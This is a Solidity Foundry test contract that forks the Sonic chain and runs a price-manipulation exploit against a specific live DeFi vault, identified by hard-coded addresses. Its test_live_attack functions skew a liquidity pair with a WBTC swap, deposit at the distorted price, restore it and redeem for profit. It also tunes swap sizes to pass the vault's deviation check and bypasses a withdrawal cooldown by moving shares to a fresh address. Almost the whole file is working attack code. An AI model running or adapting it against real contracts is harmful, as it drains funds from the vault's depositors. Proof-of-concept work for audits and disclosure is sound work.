// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
    function warp(uint256) external;
    function load(address, bytes32) external view returns (bytes32);
    function store(address, bytes32, bytes32) external;
    function snapshotState() external returns (uint256);
    function revertToState(uint256) external returns (bool);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface ILBPair {
    function getActiveId() external view returns (uint24);
    function swap(bool swapForY, address to) external returns (bytes32);
    function getTokenX() external view returns (address);
    function getTokenY() external view returns (address);
}
interface IVault is IERC20 {
    function deposit(uint256, uint256, uint256) external returns (uint256, uint256, uint256);
    function previewShares(uint256, uint256) external view returns (uint256, uint256, uint256);
    function getBalances() external view returns (uint256, uint256);
    function getPrice() external view returns (uint256);
    function getStrategy() external view returns (address);
    function getCurrentRound() external view returns (uint256);
    function queueWithdrawal(uint256, address) external returns (uint256);
    function redeemQueuedWithdrawal(uint256, address) external returns (uint256, uint256);
    function getOperators() external view returns (address, address);
    function isDepositsPaused() external view returns (bool);
    function totalSupply() external view returns (uint256);
    function getOracleHelper() external view returns (address);
    function checkPriceInDeviation() external view returns (bool);
}
interface IStrategy {
    function rebalance(uint24, uint24, uint24, uint24, uint256, uint256, bytes calldata) external;
    function getLastRebalance() external view returns (uint256);
    function getOperator() external view returns (address);
}
interface ILens { function getTokenPriceNative(address) external view returns (uint256); }

contract Ex28Live {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VAULT = 0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B;
    address constant STRAT = 0xA4bbA2e13b694b4001F9c27Fed821cad93B78194;
    address constant WBTC  = 0x0555E30da8f98308EdB960aa94C0Db47230d2B9c;
    address constant USSD  = 0x000000000eCcFf26B795F73fb0A70d48da657fEf;
    address constant WS    = 0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38;
    address constant MP    = 0xf7eC55273d2Af90aCf56083B60de257D17DF15Ac;
    address constant LENS  = 0x189F3FAEE49F744b76dC0B2549a20146E836aa37;
    address constant OP    = 0x0F25e8280fB6a342c6bc54AF56d25c6e4ca0dAc0;
    address constant REF_WBTC_HOLDER = 0xf7eC55273d2Af90aCf56083B60de257D17DF15Ac;
    address constant REF_USSD_HOLDER = 0x12F1CaCDA05242ccfe4c7139a46b8545bD2b2537;
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    function setUp() public { vm.createSelectFork("https://sonic-rpc.publicnode.com", 84435990); }

    function _giveToken(address token, address refHolder, address to, uint256 amount) internal {
        uint256 bal = IERC20(token).balanceOf(refHolder);
        require(bal > 0, "ref bal zero");
        for (uint256 s = 0; s < 100; s++) {
            bytes32 slot = keccak256(abi.encode(refHolder, s));
            if (uint256(vm.load(token, slot)) == bal) {
                vm.store(token, keccak256(abi.encode(to, s)), bytes32(amount));
                return;
            }
        }
        revert("slot not found");
    }

    function _setupTokens(uint256 depUssd, uint256 wbtcAmt) internal {
        if (wbtcAmt > 0) {
            vm.prank(0x1fD4D6a6525ab9d43B399A144A7431698DA12B0b);
            IERC20(WBTC).transfer(address(this), wbtcAmt);
        }
        uint256 need = depUssd;
        address[3] memory holders = [
            address(0x26c5899d8Cf2c948e828caEeB7EC299935997B92),
            address(0xeaD4f665D24055bBAE840ac652fFa15702927494),
            address(0x12F1CaCDA05242ccfe4c7139a46b8545bD2b2537)
        ];
        for (uint256 i = 0; i < holders.length && need > 0; i++) {
            uint256 b = IERC20(USSD).balanceOf(holders[i]);
            uint256 take = b < need ? b : need;
            if (take > 0) {
                vm.prank(holders[i]);
                IERC20(USSD).transfer(address(this), take);
                need -= take;
            }
        }
        require(need == 0, "insufficient USSD");
        IERC20(USSD).approve(VAULT, type(uint256).max);
    }

    function _run(uint256 depUssd, uint256 wbtcAmt, uint256 sellAmt, bool restore, bool doManip) internal returns (int256 profit) {
        IVault v = IVault(VAULT);
        ILBPair mp = ILBPair(MP);
        ILens lens = ILens(LENS);
        _setupTokens(depUssd, wbtcAmt);
        uint256 wbtcPrice0 = lens.getTokenPriceNative(WBTC);
        uint256 ussdPrice0 = lens.getTokenPriceNative(USSD);
        uint256 fair = wbtcPrice0 * 1e18 / ussdPrice0;
        uint256 startVal = wbtcAmt * fair / 1e8 + depUssd;
        emit log_named_uint("startVal", startVal);
        emit log_named_uint("paused", v.isDepositsPaused() ? 1 : 0);
        emit log_named_uint("lastRebalance", IStrategy(STRAT).getLastRebalance());

        if (doManip) {
            IERC20(WBTC).transfer(MP, sellAmt);
            mp.swap(true, address(this));
            emit log_named_uint("manipRatioBps", lens.getTokenPriceNative(WBTC) * 10000 / wbtcPrice0);
        }
        (uint256 prevShares,,) = v.previewShares(0, depUssd);
        emit log_named_uint("previewShares", prevShares);
        (uint256 shares,,) = v.deposit(0, depUssd, 0);
        emit log_named_uint("shares", shares);
        uint256 round = v.getCurrentRound();
        if (restore) {
            uint256 wsBal = IERC20(WS).balanceOf(address(this));
            if (wsBal > 0) {
                IERC20(WS).transfer(MP, wsBal);
                mp.swap(false, address(this));
            }
        }
        emit log_named_uint("activeIdAfter", mp.getActiveId());
        emit log_named_uint("lensWbtcAfter", lens.getTokenPriceNative(WBTC));

        vm.warp(block.timestamp + 700);
        v.queueWithdrawal(shares, address(this));
        vm.warp(block.timestamp + 1 days);
        vm.prank(OP);
        IStrategy(STRAT).rebalance(0, 0, 0, 0, 0, 0, "");
        (uint256 outX, uint256 outY) = v.redeemQueuedWithdrawal(round, address(this));
        emit log_named_uint("outX", outX);
        emit log_named_uint("outY", outY);
        uint256 endVal = IERC20(WBTC).balanceOf(address(this)) * fair / 1e8
            + IERC20(USSD).balanceOf(address(this))
            + IERC20(WS).balanceOf(address(this)) * ussdPrice0 / 1e18;
        emit log_named_uint("endVal", endVal);
        profit = int256(endVal) - int256(startVal);
        emit log_named_int("profitUssd1e18", profit);
    }

    function test_probe_sell_amounts() public {
        IVault v = IVault(VAULT);
        ILBPair mp = ILBPair(MP);
        ILens lens = ILens(LENS);
        uint256 wbtcAmt = 100_000;
        _setupTokens(0, wbtcAmt);
        uint256 p0 = lens.getTokenPriceNative(WBTC);
        uint256[10] memory amts = [uint256(9000),9050,9100,9150,9200,9250,9300,9350,9400,9450];
        for (uint256 i=0; i<amts.length; i++) {
            uint256 snap = vm.snapshotState();
            IERC20(WBTC).transfer(MP, amts[i]);
            mp.swap(true, address(this));
            uint256 ratio = lens.getTokenPriceNative(WBTC) * 10000 / p0;
            bool ok = true;
            try v.checkPriceInDeviation() returns (bool) { ok = true; } catch { ok = false; }
            emit log_named_uint("amt", amts[i]);
            emit log_named_uint("ratioBps", ratio);
            emit log_named_uint("passes", ok ? 1 : 0);
            vm.revertToState(snap);
        }
    }

    function test_live_attack_20k() public {
        int256 p = _run(20_000e18, 10_000, 9_000, true, true);
        require(p > 0, "no profit");
    }
    function test_live_attack_500() public {
        int256 p = _run(500e18, 10_000, 9_000, true, true);
        require(p > 0, "no profit");
    }
    function test_live_attack_300() public {
        int256 p = _run(300e18, 10_000, 9_000, true, true);
        require(p > 0, "no profit");
    }
    function test_live_attack_7000() public {
        int256 p = _run(7_000e18, 10_000, 9_000, true, true);
        require(p > 0, "no profit");
    }
    function test_live_negative_control_no_manip() public {
        int256 p = _run(20_000e18, 10_000, 0, false, false);
        emit log_named_int("controlProfitUssd1e18", p);
        require(p < 1e18, "control unexpectedly profitable");
    }
    function test_cooldown_bypass_via_transfer() public {
        IVault v = IVault(VAULT);
        _setupTokens(1_000e18, 0);
        (uint256 shares,,) = v.deposit(0, 1_000e18, 0);
        address fresh = address(0xB0B);
        v.transfer(fresh, shares);
        vm.prank(fresh);
        uint256 round = v.queueWithdrawal(shares, address(this));
        emit log_named_uint("queuedRoundNoWait", round);
    }
}
